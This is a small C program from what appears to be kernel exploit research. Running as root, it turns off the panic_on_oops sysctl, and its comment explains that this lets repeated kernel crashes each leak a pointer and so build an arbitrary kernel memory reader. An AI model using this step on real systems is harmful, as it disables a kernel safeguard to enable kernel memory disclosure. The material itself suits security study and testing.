/* Can panic_on_oops be turned off at runtime, so that an OOPS only kills the
 * faulting task and the kernel keeps running?
 *
 * That single property is what turns the "crash reveals one pointer" oracle
 * into an arbitrary kernel memory reader: each fault leaks one value, and we can
 * afford many of them.  CONFIG_PANIC_ON_OOPS=y and oops=panic are one-way, but
 * the sysctl is 0644 and we run as root.
 */
#define _GNU_SOURCE
#include <fcntl.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[oo] uid=%d\n", getuid());

    const char *p = "/proc/sys/kernel/panic_on_oops";
    int fd = open(p, O_RDONLY);
    if (fd < 0) { printf("[oo] open read failed: %s\n", strerror(errno)); return 1; }
    char b[32] = {0};
    ssize_t n = read(fd, b, sizeof b - 1);
    close(fd);
    printf("[oo] panic_on_oops = %s", n > 0 ? b : "(read failed)\n");

    fd = open(p, O_WRONLY);
    if (fd < 0) {
        printf("[oo] not writable: %s\n", strerror(errno));
        return 1;
    }
    ssize_t w = write(fd, "0\n", 2);
    close(fd);
    printf("[oo] write returned %zd\n", w);

    fd = open(p, O_RDONLY);
    b[0] = 0;
    n = read(fd, b, sizeof b - 1);
    close(fd);
    printf("[oo] panic_on_oops now = %s", n > 0 ? b : "(read failed)\n");
    return 0;
}
